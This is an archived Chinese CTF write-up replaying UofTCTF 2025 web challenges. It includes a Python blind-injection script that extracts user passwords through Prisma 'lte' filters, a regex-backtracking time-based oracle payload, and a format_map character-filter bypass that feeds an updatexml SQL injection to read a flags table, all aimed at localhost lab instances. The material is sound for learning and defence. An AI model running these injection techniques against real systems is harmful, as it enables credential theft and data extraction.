---
title: UofTCTF复现 | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2025/11/UofTCTF%E5%A4%8D%E7%8E%B0wp
published_at: '2025-04-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: UofTCTF复现
license: 版权归原作者所有
content_hash: sha256:0e5f48ef4f39db4344266411c322ec5d13833ae38ad2d684687e776fb0604973
---

> **原文标题**：UofTCTF复现 | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2025/11/UofTCTF%E5%A4%8D%E7%8E%B0wp>
> **发布日期**：2025-04-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章复现了UofTCTF中的Web题目Scavenger和Prismatic Blogs。Scavenger是签到题但涉及多个步骤；Prismatic Blogs通过分析posts请求和seed.js发现flag在未发布文章中，尝试绕过published限制时遇到类型错误，转而利用title、body和authorid字段进行类似SQL注入的攻击，探索了Prisma中where条件的AND默认关系及使用lte等操作符进行盲注的可能性。

UofTCTF复现

# web

## Scavenger

虽然是签到题，但还是挺麻烦的

### 1

![image-20251031150618998](./images/01.webp)

### 2

![image-20251031150834426](./images/02.webp)

### 5

![image-20251031151422153](./images/03.webp)

### 7

![image-20251031151520445](./images/04.webp)

![image-20251031151541274](./images/05.webp)

### 4

![image-20251031151626112](./images/06.webp)

### 6

![image-20251031151708987](./images/07.webp)

### 3

![image-20251031151746577](./images/08.webp)

## prismatic blogs

首先看到posts的请求设置了published为true

同时查看seed.js，发现flag确实在published为false的文章里面

丢给ai
ai说post那个地方可以用

SQL

```sql
{
  where: {
    OR: [
      {
        published: "true"
      }
    ],
    published: true
  }
}
```

这样的结构绕过published=true

但实际不行

调试报错

![image-20251031193138956](./images/09.webp)

提示类型不符报错

由于会被认定为string所以说只能从string的变量入手

只有tittle body和authorid指向的name和password

那只能进行类似sql注入的办法，从name和password入手了

问了下ai，他给出的可能能用到的有gt lt等，看起来有点像mongodb

并且

> Prisma 的 `where` 条件中，**所有顶层字段默认是 `AND` 关系**。

所以无法在published同层使用OR，和他同层的默认是and，所以and or都只能在下一层才有用

尝试用过lte即<=来进行盲注

Python

```py
import requests

users = ["White", "Bob", "Tommy", "Sam"]
up = {}
dict = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
passwd = ""
for user in users:
    for i in range(32):
        for j in range(len(dict)):
            res = requests.get(
                f"http://localhost:32771/api/posts?author[name]={user}&author[password][lte]={passwd+dict[j]}"
            ).json()
            if len(res["posts"]) > 0:
                passwd += dict[j - 1]
                print(passwd)
                break

    up[user] = passwd[:-1] + dict[dict.index(passwd[-1]) + 1]
    passwd = ""

print(up)
# {'White': '3pCtWJfabwPlo6qNgGS1P4', 'Bob': '8AXCgMish5Zn59rSXjM', 'Tommy': 'OZuSyfPSxlwZuipoyWETQ9', 'Sam': 'AIIr7DxG3EarBQu'}

for user, password in up.items():
    res = requests.post('http://localhost:32771/api/login', json={"name":user, "password":password}).text
    if "Flag" in res:
        print(res)
        break
```

## Code DB

阅读代码发现他能够匹配flag但是匹配到之后发现是flag.txt的的话不回显

第一反应是php的正则rce，但他不是php也没用那个模式

第二想法是找有什么方法能够从其他路子带出，但是也没找到方法

然后是无回显，可能是盲注，布尔不行因为回显都一样，可能是时间，但是我一直以为正则都是秒完的

看wp发现他是NFA正则引擎存在回溯机制

> [PHP利用PCRE回溯次数限制绕过某些安全限制 | 离别歌](https://www.leavesongs.com/PENETRATION/use-pcre-backtrack-limit-to-bypass-restrict.html)
>
> [UofTCTF-2025-web-复现|糖果屋](https://lally.top/archives/1de10bcc-1701-4afc-bdf5-8047ab1f74e7#)

所以可以通过构造正则表达式

1. 以flag的前几位开头，如果匹配到开头那么他就会继续往后造成回溯，如果没有匹配到则直接结束
2. 多个`.*`匹配到结尾，这n个`.*`会造成o(n)次回溯，第一个会匹配到flag后到倒数n-1位，然后后面的会各往后匹配1位
3. 然后后面跟上一个不可能的结尾，会导致他往前回溯，并将前面的几个`.*`挤占，造成`o(m*n)`次的回溯（好像是这个数量级，如果我没有理解错的话）
4. 如果跟上多个不可能的结尾，那就会造成`o(t*m*n)`次回溯

所以构造如下：

INI

````````ini
/^(?=uoftctf\{a).*.*.*.*.*.*.*.*.*.*.*.*.*```````$/
````````

![image-20251109154655396](./images/10.webp)

时间盲注达成，写个脚本跑出来即可

## prepared-1

看附件，有密码，登进去没有用

然后发现原本python f字符串搞定的事他给绕了一大圈，漏洞点应该就在这里

![image-20251109172105953](./images/11.webp)

进去看

![image-20251109193828030](./images/12.webp)

他while循环替换会导致他替换的不只有u和p，用户后续传进来的也会触发

看wp

由于`.format_map()`会对格式化占位符 `{}` 内的表达式进行“字段查找”

于是就能够造出下表所示的替换对

Python

```python
replacements = {
    "'": "{password.__class__.__doc__[11]}",
    " ": "{password.__class__.__doc__[14]}",
    "-": "{password.__class__.__doc__[15]}",
    ",": "{password.__class__.__doc__[42]}",
    "(": "{password.__class__.__doc__[3]}",
    ")": "{password.__class__.__doc__[13]}"
}
```

![image-20251109200151135](./images/13.webp)

用别的obj也能实现类似效果

这样就饶过字符过滤了，剩下的就是正常的sql inject了

Python

```python
import requests

CONDITION_TEMPLATE = "1' or updatexml(1,concat(0x7e,(select substr(flag,1,30) from flags),0x7e),1) or '1'='1"

TRANSLATIONS = {
    "'": ("{password.__doc__[11]}", ""),
    " ": ("{password.__doc__[14]}", ""),
    "(": ("{password.__doc__[3]}", ""),
    ")": ("{password.__doc__[13]}", ""),
    "-": ("{password.__doc__[15]}", ""),
    ",": ("{password.__doc__[42]}", ""),
    ";": ("{semicolon.__init__.__globals__[re].sub.__doc__[181]}", "{semicolon}"),
    "/": ("{slash.__init__.__globals__[re].__doc__[2223]}", "{slash}")
}

for k, v in TRANSLATIONS.items():
    CONDITION_TEMPLATE = CONDITION_TEMPLATE.replace(k, v[0])
    print(CONDITION_TEMPLATE)

url = "http://localhost:32776/"
res = requests.post(url, data={"username": CONDITION_TEMPLATE, "password": "123456"})
print(res.text)
```

他无法一次性全部输出所以用一下substr截一下

## Timeless

[#web](/tags/web/) [#CTF复现](/tags/CTF%E5%A4%8D%E7%8E%B0/) [#UofTCTF](/tags/UofTCTF/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2025/11/UofTCTF%E5%A4%8D%E7%8E%B0wp/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
